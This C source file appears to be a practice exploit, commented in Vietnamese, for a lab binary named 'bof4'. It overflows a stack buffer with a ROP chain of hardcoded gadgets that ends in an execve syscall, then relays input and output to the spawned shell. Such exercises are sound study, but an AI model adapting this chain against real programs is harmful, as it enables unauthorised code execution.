#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>
#include <sys/types.h>
#include <signal.h>
#include <stdint.h>

int main(void){

/*

| padding -> ret | pop_rdi | boxstatic_vaddr | gets_vaddr | pop_rax + syscall | pop_rdi | boxstatic_vaddr | Pop_Rsi | vaddr trỏ tới 0 | pop_rdx | 8 vaddr trỏ tới 0 | | padding 0x28 (bỏ add rsp, 0x28) | syscall_ret |

*/

	uint64_t pop_rax = 0x0000000000401001; // mấy cái này hardcode trong program, gọi là gadget
	uint64_t pop_rdi = 0x000000000040220e;
	uint64_t pop_rsi = 0x00000000004015ae;
	uint64_t pop_rdx = 0x00000000004043e4;
	uint64_t system_call = 0x000000000040132e;
	uint64_t symbol_gets = 0x401510;
	uint64_t ret = 0x401002;
	uint64_t boxstatic_vaddr = 0x406c80;
	uint64_t tmp_zero = 0;
	uint64_t syscall_number = 0x3b;
	char buf[1000];

	int offset = 88;

	memset(buf,'A',offset); // tạo 88 'A' gọi là padding
	memcpy(buf+offset, &ret , 8); //ret, stack alignment
	offset += 8;
	memcpy(buf+offset,&pop_rdi, 8); // sau 88, copy địa chỉ pop_rdi vào

	printf("[DEBUG] POP_RDI Send %p into buffer has offset = %d\n", &pop_rdi, offset);

	offset += 8;
	memcpy(buf+offset, &boxstatic_vaddr, 8); // sau khoảng địa chỉ pop_rdi copy tiếp địa chỉ rw- của program
	offset += 8;
	memcpy(buf+offset, &symbol_gets, 8); // thêm cái địa chỉ hàm gets sẵn trong chương trình
	offset += 8;

	memcpy(buf+offset, &pop_rax, 8);
	offset += 8;
	memcpy(buf+offset, &syscall_number, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdi, 8);
	offset += 8;
	memcpy(buf+offset, &boxstatic_vaddr, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rsi, 8);
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdx, 8); /*pop rdx ; add rsp, 0x28 ; ret

					   chắc mọi người vẫn chưa biết, chủ quan mấy cái gadget như "pop rdx"
					   thôi mà quên nhìn "add rsp, 0x28" là một sai lầm
					   chính vì thế nó đã ngốn của tôi gần 1 tuần để chiến
					   đấu với con bug rất lạ. Access thẳng tới biến môi
					   trường của hệ thống shell hiện tại mà ko rõ nguyên do

					   dễ hiểu: "rsp + 0x28" rồi, "ret = pop rip" thì lấy
					   rsp hiện tại đưa vào rip, và thực thi các biến môi
					   trường bên dưới và gây sigsegv
					*/
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8); //8 byte là để lắp đầy stack, pop vô cho rdx
	offset += 8;

	memset(buf+offset, 'B', 0x28); /* Mấu chốt fix lỗi
					  ở đây tôi cho padding 0x28, trùng với
					  giá trị cộng vào rsp. Để dịch lên lại
					  địa chỉ thấp, xem như gỡ bỏ lệnh "add rsp, 0x28".

					  Lúc này tới systemcall phía trước mà ko
					  truy cập lung tung
					
					*/
	offset += 0x28;
	
	memcpy(buf+offset, &system_call, 8);
	offset += 8;
	
	int pipefd[2]; //communicate 2D
	int pipefd_child[2];

	pipe(pipefd);
	pipe(pipefd_child);

	pid_t process = fork();

	if(process == 0){
		//child
	
		
		close(pipefd[1]);
		close(pipefd_child[0]);

		dup2(pipefd_child[1],1);
		dup2(pipefd[0],0); //cái này chuyển đầu đọc sang stdin, sở dĩ dùng dup2 + pipe là cho write trực tiếp, đỡ phải nhập tay

		close(pipefd[0]);
		close(pipefd_child[1]);

		//raise(SIGSTOP); // lý do là dừng để tồn tại PID cho gdb bên dưới truy cập
		execl("./bof4","bof4",(char *)NULL);
	}else if(process < 0){
	
		perror("[-] Failed create a process: ");
		return -1;
	}

	close(pipefd[0]);
	write(pipefd[1],buf,offset);
	write(pipefd[1], "\n", 1);

	//close(pipefd[1]);

	int status;

	//giao tiep 2 chieu
	fd_set fds;
	char temp[1000];

	printf("[*] Send %d into the program\n", offset);
	printf("[*] Process was created has PID: %d\n",process);

/*
	char full_cmd[1200];
	snprintf(full_cmd, sizeof(full_cmd),
    		"xfce4-terminal --geometry=140x45 --title='GDB - bof4' -e "
    		"\"gdb -q -p %d "
    		"-ex 'source /usr/share/pwndbg/gdbinit.py' " // phần này chỉ import cái pwntools vào
			"-ex 'continue' " //continue đệm cho việc tiếp tục
			"-ex 'b*main+305' " // break cái main để gọi nhanh hơn
			"-ex 'continue' " // 
			"-ex 'continue' " //  } Mấy cái này có lý do hết nhé
			"-ex 'ni' "       //  } Padding sao cho tới cái call khởi tạo libc
			"-ex 'ni' "       // 
			"-ex 'b*0x00000000004011be' " // break cái vaddr tĩnh của chương trình
			"-ex 'c'\" " //continue để lia tới nhanh hơn
			,process);


	if (fork() == 0) {
    	system(full_cmd);
   		_exit(0);
	}
*/

while(1){
	FD_ZERO(&fds);
	FD_SET(0,&fds);
	FD_SET(pipefd_child[0],&fds);

	if(select(pipefd_child[0] + 1, &fds, NULL, NULL, NULL) < 0) break;
	
	if(FD_ISSET(0,&fds)){
		int n = read(0,temp,sizeof(temp));
		if(n <= 0) break;
		write(pipefd[1],temp,n);
	}

	if(FD_ISSET(pipefd_child[0], &fds)){
		int n = read(pipefd_child[0],temp,sizeof(temp));
		if(n <= 0) break;
		write(0,temp,n);
	}

} 

	if (waitpid(process, &status, 0) == -1) { // cái này đợi chương trình con, cũng khá quan trọng
        perror("waitpid");
        return 1;
    }

	close(pipefd[1]);
	close(pipefd_child[1]);
	return 0;
}
